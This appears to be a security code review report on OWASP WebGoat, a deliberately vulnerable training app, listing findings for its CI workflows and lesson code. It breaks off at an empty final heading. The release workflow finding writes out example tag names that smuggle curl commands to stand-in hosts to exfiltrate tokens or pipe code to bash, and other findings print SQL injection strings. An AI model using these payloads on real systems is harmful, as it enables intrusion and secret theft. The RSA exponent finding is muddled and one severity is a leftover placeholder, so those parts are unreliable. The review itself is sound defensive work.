
## .github/workflows/build.yml

### [MEDIUM] Pull requests run with default token permissions and no explicit `permissions`
- **File**: `.github/workflows/build.yml:3`
- **CWE**: CWE-732
- **Evidence**:
```
  on:
      pull_request:
          paths-ignore:
```
- **Explanation**: The workflow does not set `permissions:`, so `GITHUB_TOKEN` inherits the repository/default permissions for `pull_request` events. On branches/PRs where write token access is allowed, PR-controlled steps (`mvn verify`, local composite action, third-party pre-commit actions) can use the token to read/modify repository or organization resources. Add an explicit read-only token, e.g. `permissions: { contents: read }`, and avoid write-capable workflows for untrusted code.

### [MEDIUM] Third-party Actions pinned to mutable tags instead of full commit SHAs
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-829
- **Evidence**:
```
              -   name: Pre-commit checks
                  uses: pre-commit/action@v3.0.1
              -   name: pre-commit-c-lite
                  uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: `pre-commit/action@v3.0.1` and `pre-commit-ci/lite-action@v1.2.0` are referenced by mutable version tags rather than immutable commit SHAs. If those tags are moved or compromised, a future PR build could execute attacker-controlled CI code in a workflow that checks out and builds pull-request code. Pin these (and other third-party actions) to full 40-character commit SHAs and keep Dependabot/Renovate updating them.

### [LOW] Official actions referenced by major-version tags
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-829
- **Evidence**:
```
              -   name: Checkout git repository
                  uses: actions/checkout@v7
```
- **Explanation**: `actions/checkout@v7` and `actions/setup-python@v7` are mutable major-version tags. A tag retarget/compromise would change the code executed in CI. Pin to full commit SHAs for stricter integrity.

## .github/workflows/release.yml

### [HIGH] Command injection via unsanitized tag name (`github.ref_name`) in shell steps
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: Build with Maven
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: Tag names are attacker-controlled (any user with permission to push tags) and git ref names permit shell metacharacters such as `;`, `$(`, `` ` ``, `|`, `&` (space is forbidden but those are not). The `${{ github.ref_name }}` expression is textually substituted into the `run:` script before the shell executes it, and line 30 additionally substitutes the derived `env.WEBGOAT_MAVEN_VERSION` directly into a shell command line. A tag named e.g. `v$(curl evil.example/$GITHUB_TOKEN -d "$(cat ~/.aws/...)")` (or simply `v1;curl evil|bash`) would cause arbitrary shell execution inside the release job, which runs with `contents: write`, the `release` environment, `GITHUB_TOKEN`, and `DOCKERHUB_USERNAME`/`DOCKERHUB_TOKEN` secrets, and pushes release artifacts and Docker images. This is a release-time RCE/secret-exfiltration primitive. The `github.repository == 'WebGoat/WebGoat'` guard only excludes forks; it does not stop an authorized user (or a compromised tag push) from weaponizing a tag.

### [MEDIUM] Third-party actions pinned by mutable tag instead of commit SHA
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```
      - name: "Create release"
        uses: softprops/action-gh-release@v3
      ...
      - uses: docker/build-push-action@v7.3.0
      - uses: devops-infra/action-commit-push@v1.5.0
```
- **Explanation**: Actions such as `softprops/action-gh-release@v3`, `docker/*`, and `devops-infra/action-*` are referenced by floating major-version tags. A compromise of any of these repositories (or a re-tagged release) would silently change the code running in this workflow with `contents: write` and Docker Hub credentials, enabling tampering with published release artifacts and container images. Actions handling release credentials and publishing artifacts should be pinned to an immutable commit SHA.

## Dockerfile

_No vulnerabilities found._

## pom.xml

_No vulnerabilities found._

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Deserialization-triggered command execution via `readObject`
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-78 (OS Command Injection)
- **Evidence**:
```
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: `readObject` runs automatically when a `VulnerableTaskHolder` is deserialized. Any attacker who can supply the serialized payload controls `taskAction`, and the only validation is a `startsWith("sleep")/("ping")` check plus a 22-character length cap. Because the string is passed to `Runtime.exec(String)` (which tokenizes on whitespace, not a shell), an attacker can still run commands such as `ping <host> ...` / `sleep <seconds>` with attacker-chosen arguments, triggering command execution / internal scanning as a side effect of deserialization. Any endpoint or service that deserializes untrusted Java objects including this class is therefore remotely exploitable for command execution, and the time-window/filter checks (lines 54-60, 63-64) are bypassable and not a real boundary — they do not validate or sanitize the command. `LocalDateTime.now()` may not be `null`, but `taskAction` itself is unvalidated beyond the prefix check, so the filter should not be relied on as a security control. Do not deserialize untrusted data; validate/allow-list arguments via a structured approach and run with least privilege.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: All state-changing endpoints (e.g., `/mail` POST, admin actions) accept cross-site requests without CSRF tokens, allowing an attacker to forge authenticated requests (e.g., state-changing posts) on behalf of logged-in users via a malicious page.

### [HIGH] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-16
- **Evidence**:
```
          .headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security's default headers removes protections such as X-Content-Type-Options, X-Frame-Options/frame-ancestors, Referrer-Policy, and CSP, leaving the app vulnerable to clickjacking, MIME-sniffing attacks, and injection/XSS exploitation in browsers.

### [HIGH] Plaintext password handling via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: Passwords are stored/compared in plaintext (token/encoded with the no-op encoder), so any compromise of the user store or any backend leakage exposes credentials, and authentication offers no cryptographic protection of passwords.

### [MEDIUM] Actuator endpoints publicly permitted
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-284
- **Evidence**:
```
                          "/registration",
                          "/register.mvc",
                          "/actuator/**")
                      .permitAll()
```
- **Explanation**: All `/actuator/**` endpoints (e.g., health, info, metrics, env, beans depending on exposure) are reachable without authentication, disclosing application internals, environment properties, beans, and potentially other sensitive runtime data.

### [MEDIUM] Mail ingestion endpoint publicly permitted
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-284
- **Evidence**:
```
                      .requestMatchers(HttpMethod.POST, "/mail")
                      .permitAll()
```
- **Explanation**: Unauthenticated POST to `/mail` lets any external party inject mail into the mailbox without identity or authorization checks, enabling spam, tampering, or unauthorized delivery of mail (depending on how the mailbox is consumed downstream).

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Unauthenticated mailbox delete — anyone can wipe all mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The `DELETE /mail` endpoint has no authentication or authorization check and calls `deleteAll()` on the repository, removing the entire mailbox (including other users' mail) rather than the caller's own messages. Any anonymous or low-privilege client can send this request and destroy all stored emails, causing denial of service to the mailbox feature and data loss.

### [HIGH] Unauthenticated arbitrary email creation — can write mail to any recipient
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-306 (Missing Authentication for Critical Function) / CWE-284
- **Evidence**:
```
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: `POST /mail` accepts an `Email` from the request body with no authentication/authorization check and no restriction on the recipient field. An attacker can create messages addressed to arbitrary users' mailboxes (and inflate storage), spoofing/poisoning other users' mail. Only the receipt time is server-controlled; the recipient and body are fully attacker-controlled.

### [MEDIUM] Anonymous access to mailbox endpoints with predictable "anonymous" recipient
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:34`
- **CWE**: CWE-306
- **Evidence**:
```
  @GetMapping("/mail")
  public ModelAndView mail(Authentication authentication, Model model) {
    String username = (null != authentication) ? authentication.getName() : "anonymous";
    ...
    List<Email> emails = mailboxRepository.findByRecipientOrderByTimeDesc(username);
```
- **Explanation**: When authentication is absent, the controller treats the caller as the literal recipient `"anonymous"` and returns (and marks read) any emails addressed to that recipient, and the unread-count endpoint does the same. Access is not gated by security config shown here; combined with the unauthenticated POST above, a shared `"anonymous"` mailbox is trivially readable/writable.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL injection via username in schema creation
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username (attacker-controlled via registration/reset flows) is concatenated directly into a SQL statement. A username containing a `"` and extra SQL (e.g. `x"; DROP SCHEMA...;--` or a crafted identifier) breaks out of the quoted identifier and executes arbitrary DDL/DML as the DB role (`authorization dba`). This can corrupt, wipe, or bypass per-user data isolation (each user gets their own schema), and the adjacent `flywayLessons.apply(webGoatUser.getUsername())` also propagates the unsanitized username into Flyway configuration. No input validation on username is present in this file.

### [MEDIUM] Plaintext password storage
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:44`
- **CWE**: CWE-256
- **Evidence**:
```
var webGoatUser = userRepository.save(new WebGoatUser(username, password));
```
```
userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: `addUser` and `resetPassword` persist plain-text passwords (the code/doc explicitly note `NoOpPasswordEncoder`). Anyone with read access to the user store, logs, or a SQL injection (e.g. the schema-creation flaw above) can harvest all credentials in cleartext. Credentials are never hashed or salted before storage.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication/account-verification bypass via missing-key logic flaw and hardcoded user ID
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287 (Improper Authentication) / CWE-863 (Incorrect Authorization)
- **Evidence**:
```
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions...equals(...)) {
      return false;
    }
    ...
    // else
    return true;
  }
```
- **Explanation**: The size check only requires that the submitted map contain two entries; it does not require the correct keys. The per-question checks are guarded by `containsKey`, so an attacker who submits a map with two entries for arbitrary/unrelated keys (e.g. `{"foo":"bar","baz":"qux"}`) passes the size check (2 == 2) and skips both verification checks, reaching the `return true` path. Additionally, the method ignores its `userId` parameter entirely and always checks against the hardcoded `verifyUserId` store, so any supplied user ID is treated as the same verified identity. Net effect: the account-verification check can be bypassed to confirm a user without providing the correct security-question answers. This is the intentionally insecure logic of the AuthBypass training lesson; in any real deployment it would permit impersonating the verified user.

### [MEDIUM] Hardcoded security answers and user ID in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
  private static final Integer verifyUserId = 1223445;
  ...
  userSecQuestions.put("secQuestion0", "Dr. Watson");
  userSecQuestions.put("secQuestion1", "Baker Street");
```
- **Explanation**: Verification credentials and the identity stored for them are committed in source, so any reader of the repository can obtain both the expected answers and the fixed user ID, defeating the verification in any non-teaching context.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [SEVERITY] SQL injection via string concatenation in PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:44`
- **CWE**: CWE-89
- **Evidence**:
```
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: `username_login` and `password_login` are request parameters concatenated directly into the SQL string despite using a PreparedStatement with no bind parameters (`?`). An attacker can break out of the string literals in `password_login` (e.g. a value like `x' or '1'='1` or a UNION/boolean-based payload) to alter the query, bypass the login check, or extract data. Although `username_login` is constrained to `"Larry"`, `password_login` is fully attacker-controlled, so the injected payload reaches the SQL engine unescaped and unparameterized.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA generated with weak Fermat-prime public exponent

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-320 (Use of Password Hash with Insufficient Computational Effort — misapplied; closest: weak cryptographic parameters) / CWE-321 (Use of Hard-Coded Cryptographic Key — no; parameters)
- **Evidence**:
```
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The key pair is generated with the public exponent drawn from {3, 5, 17, 257, 65537} instead of a standard value (e.g., 65537), and the commented-out secure initialization (`keyPairGenerator.initialize(2048);`) shows the weak configuration is intentional/shipped. A tiny exponent (e.g., 3) is a well-known weak RSA parameter: with public exponent 3, low-entropy/small-message or structured inputs can be recovered or forged (textbook RSA attacks such as the cube-root/common-factor attacks apply when the private exponent is small relative to the modulus, and small-e HMAC-RSA/signature-splitting weaknesses become plausible). This is a concrete weak-cryptographic-parameter weakness in an application whose purpose is handling signatures over attacker-influenced messages, and it is exploitable in the same code path (`signMessage`/`verifyMessage`) that uses these keys.

_Note: This file is part of OWASP WebGoat, a deliberately vulnerable training application; the weak exponent is intentional. No other real vulnerabilities (injection, XSS, auth, session, secrets, deserialization, SSRF, path traversal, open redirect, etc.) are present in this file._

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

Note: this file is part of WebGoat, an intentionally vulnerable training application; the MD5 usage is the purpose of the exercise. I report only the concrete weaknesses present in the code itself.

### [MEDIUM] Use of MD5 for hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-328
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
```
- **Explanation**: MD5 is broken and unsalted; the digest is returned in the clear (`getMd5`, line 46), so anyone can trivially reverse/brute-force the secret from the response. This is exactly what the lesson illustrates, but as code it is a concrete weakness (weak/collision-prone hash plus unsalted storage/transmission).

### [LOW] Insecure randomness for secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is not a CSPRNG; with a tiny 5-value secret set it is predictable, making the "selected" secret recoverable and the exercise trivially solvable by prediction rather than by the intended attack path.

No other exploitable issues (e.g., injection, auth flaws) are present in this file; the `getSha256` session-attribute mismatch (`sha256` vs `sha256Hash`) is a functional bug, not a security defect.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Private key exposed over HTTP response

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:37-50`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```java
@RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
@ResponseBody
public String getPrivateKey(HttpServletRequest request)
    throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

  String privateKey = (String) request.getSession().getAttribute("privateKeyString");
  if (privateKey == null) {
    KeyPair keyPair = CryptoUtil.generateKeyPair();
    privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
    request.getSession().setAttribute("privateKeyString", privateKey);
    request.getSession().setAttribute("keyPair", keyPair);
  }
  return privateKey;
}
```
- **Explanation**: The endpoint serves the session-stored RSA private key in the HTTP response body. Any client holding a valid session cookie can retrieve the private key, enabling forgery of signatures and decryption of any data encrypted to the corresponding public key. Session-stored key material is also kept in server-side memory and returned in clear text rather than protected/rendered as opaque challenge material.

Note: this matches WebGoat's deliberately vulnerable lesson design, but as a code review finding it is a genuine sensitive-data exposure.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Insecure Java deserialization of untrusted input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
b64token = token.replace('-', '+').replace('_', '/');

try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is Base64-decoded and passed directly to `ObjectInputStream.readObject()` with no type allowlist, no `ObjectInputFilter`, and no safe gadget-class restriction. An attacker who controls the token can supply a serialized payload that, when deserialized, executes arbitrary code (e.g., via known gadget chains in the application's dependency stack) — leading to remote code execution in the application process. Note this endpoint is the intentional vulnerable lesson in WebGoat (a deliberately insecure training app); outside that training context it is a critical flaw. Any real deployment of this code must not deserialize untrusted data without an `ObjectInputFilter`/allowlist and, ideally, not rely on Java serialization at all (use a safe format such as JSON).

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session identifier generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are built from a single incrementing static counter combined with the current epoch millisecond. An attacker who can observe or guess an existing session ID can enumerate the nearby values (`id`, `id+1`, `id+2`, ... combined with plausible timestamps) and present a valid, authenticated session token to hijack an authenticated user's session. The increment and timestamp provide only coarse randomness and no per-session entropy. (Note: this is an intentionally weakened lesson, but as written in the code it is a genuinely exploitable weakness.)

### [MEDIUM] Unsynchronized mutable session queue shared across threads
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24`
- **CWE**: CWE-362 (Concurrency / Race Condition)
- **Evidence**:
```java
private Queue<String> sessions = new LinkedList<>();
```
- **Explanation**: `LinkedList` is not thread-safe, and `sessions.contains()` / `sessions.add()` / `sessions.remove()` are not guarded. Under concurrent requests, checks and inserts can interleave, leading to incorrect session validity decisions and unreliable session accounting (e.g., stale/duplicated entries or capacity eviction races), which can undermine the authenticated-session check at lines 40-44.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure direct object reference — unauthenticated profile modification across users
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:51`
- **CWE**: CWE-639
- **Evidence**:
```java
String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
// this is where it starts ... accepting the user submitted ID and assuming it will be the same
// as the logged in userId and not checking for proper authorization
// Except that this is a vulnerable app ... so we will
UserProfile currentUserProfile = new UserProfile(userId);
if (userSubmittedProfile.getUserId() != null
    && !userSubmittedProfile.getUserId().equals(authUserId)) {
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
```
- **Explanation**: The `PUT /IDOR/profile/{userId}` handler trusts the `userId` path variable and the submitted profile's `userId` without verifying that the authenticated session belongs to that target. Any authenticated user can supply an arbitrary `userId` and self-asserted `userId`/`role`/`color` in the JSON body and modify another user's profile (e.g., elevate a profile's role or set color to red), with the updated object stored in session and returned. This is an intentional insecure-direct-object-reference lesson in WebGoat: the endpoint only checks that the submitted `userId` differs from the auth user (which is exactly the case when the attack should be blocked) instead of enforcing authorization, so cross-user writes are possible.

Note: this is the deliberately vulnerable WebGoat training lesson, so the flaw is intentional and should not be "fixed" in the upstream teaching app; the finding describes the inherent weakness of the code as presented.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Missing horizontal access control in profile lookup (IDOR)
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49`
- **CWE**: CWE-639
- **Evidence**:
```
if (userId != null && !userId.equals(authUserId)) {
  // on the right track
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
```
- **Explanation**: The endpoint takes `userId` from the path and returns that user's profile without verifying that the authenticated session user is allowed to view it. Any authenticated session (e.g., "tom") can pass any arbitrary userId and retrieve another user's profile data. The code even notes the missing horizontal access control check. This is a horizontal authorization bypass (insecure direct object reference) that can expose other users' PII.

Note: this file is an OWASP WebGoat lesson intentionally designed to demonstrate IDOR for training purposes, so the flaw is expected/by design — it should not be treated as a defect in a production deployment. In any non-training context it is exploitable as described.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded credentials and JWT signing secret in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The login password and the HS512 signing key are committed as plaintext string literals in source. Anyone with read access to the repository (or the shipped artifact/bytecode) can log in as the hardcoded user or re-sign valid JWTs with the same key, including forging admin/user claims.

### [HIGH] JWT parser does not restrict accepted algorithms
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91`
- **CWE**: CWE-347
- **Evidence**:
```
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
```
- **Explanation**: The parser is not configured with `setAllowedAlgorithms(...)`, so token validation depends solely on the presence of a signing key rather than an explicit allowlist. This enables JWT algorithm-confusion/downgrade scenarios (e.g., alg confusion against weaker/unsigned verification paths), allowing a forged token to be accepted where a valid HS512-signed token was intended.

### [MEDIUM] Expired JWT claims are reused to mint new tokens
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124`
- **CWE**: CWE-613
- **Evidence**:
```
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
```
- **Explanation**: When a token is expired, the attacker-controlled claims from the expired token are still used to identify the user and, combined with a valid refresh token, to issue a brand-new access token via `createNewTokens(user)`. Expiry of the access token provides no revocation effect; an expired token plus a refresh token yields a fresh, future-dated token.

### [LOW] Refresh tokens generated with a non-cryptographic RNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-338
- **Evidence**:
```
String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: `RandomStringUtils.randomAlphabetic` uses a non-cryptographic random source rather than a CSPRNG (e.g., `SecureRandom`). Predictable/guessed refresh tokens may be valid against `validRefreshTokens.contains(refreshToken)`, letting an attacker redeem a stolen or predicted refresh token and obtain new tokens.

### [LOW] Refresh token list is a plain in-memory ArrayList with no concurrency control or single-use atomicity
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47`
- **CWE**: CWE-362
- **Evidence**:
```
private static final List<String> validRefreshTokens = new ArrayList<>();
```
- **Explanation**: The token set is mutated (`contains` then `remove`) non-atomically across concurrent requests, so the same refresh token can be redeemed more than once in a race (double-spend of refresh tokens) and list access can race. Refresh tokens are the long-lived credential that mints new access tokens, so a replayed token yields multiple valid sessions.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

_No vulnerabilities found._

Note on context: this file is part of OWASP WebGoat, an intentionally vulnerable training application. Its weaknesses (short/predictable shared secret, HS256, claims-based authorization) are the explicit subject of the JWT-secret lesson and are not defects to fix; the secrets list is not a production credential and the app is never meant to be deployed as-is.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [MEDIUM] Hardcoded JWT signing secret in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HS512 signing key for all access tokens is a hardcoded, publicly known value (`victory`). Anyone who reads the source or the repository (or sniffs network traffic) can forge valid, correctly-signed JWTs — including tokens with `admin=true` or arbitrary users — and defeat the `/JWT/votings` authorization checks, since the parser verifies only this key. This is a full authentication/authorization bypass.

### [HIGH] Authorization bypass via substring user check in login
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-639
- **Evidence**:
```
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is the concatenated string `"TomJerrySylvester"`, and `String.contains()` performs substring matching rather than exact equality. Any substring of that string — e.g. `user=Tom`, `user=Jerry`, or even the empty string (which contains nothing and so passes) — is treated as a valid user and gets a signed access token. An attacker can mint a token for any "user" without any credentials. The same flaw is repeated at line 144 (`!validUsers.contains(user)`) and line 180 in the vote endpoint, so the check that gates voting is equally bypassable.

### [MEDIUM] Issued JWT has no expiration and a future-dated issued-at
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
```
- **Explanation**: Only `iat` (set to 10 days in the future) and `admin`/`user` are set; no `exp` claim is ever added. Tokens remain valid indefinitely, so a leaked or reused bearer cookie works forever, and there is no server-side notion of token lifetime or revocation.

### [LOW] Session/access cookie set without security attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is created with no `HttpOnly`, `Secure`, or `SameSite` attributes. Script-accessible tokens can be stolen via XSS, and cookies are sent over plain HTTP without any transport protection, increasing exposure of the bearer credential.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL injection via attacker-controlled JWT `kid` header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
ResultSet rs =
    connection
        .createStatement()
        .executeQuery(
            "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is read directly from the untrusted JWT header (`header.get("kid")`, line 70) and concatenated into a SQL statement executed via `createStatement()` without parameterization or escaping. An attacker who controls the `Authorization`/token header (which controls `kid`) can inject arbitrary SQL, e.g. `' OR '1'='1` or a UNION/subquery against `jwt_keys`, to extract keys and bypass signature verification or read other tables. Note this endpoint is also a deliberately vulnerable WebGoat training lesson, so treat the finding as the intentional demo flaw rather than a production defect.

### [LOW] Database error details disclosed to caller
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:88`
- **CWE**: CWE-209
- **Evidence**:
```
if (errorMessage[0] != null) {
  return failed(this).output(errorMessage[0]).build();
}
```
- **Explanation**: The raw `SQLException.getMessage()` — which can include the failing query/table names and connection details — is returned in the HTTP response to the unauthenticated requester. This leaks schema and error internals that aid further exploitation of the injection above.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [LOW] Password logged in plaintext at startup
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532
- **Evidence**:
```
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The generated Admin password is written to the application log in a recoverable form. Base64 is encoding, not encryption, so anyone with read access to the logs (log shippers, log aggregators, operators with log access) can decode the credential and authenticate as Admin. Impact is sensitive-credential disclosure; note this is the intentional mechanic of the WebGoat "Log Bleeding" lesson, so it is by design rather than an unintended flaw — it should not be treated as a production-safe pattern. In any real deployment this would be a credential leakage issue.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

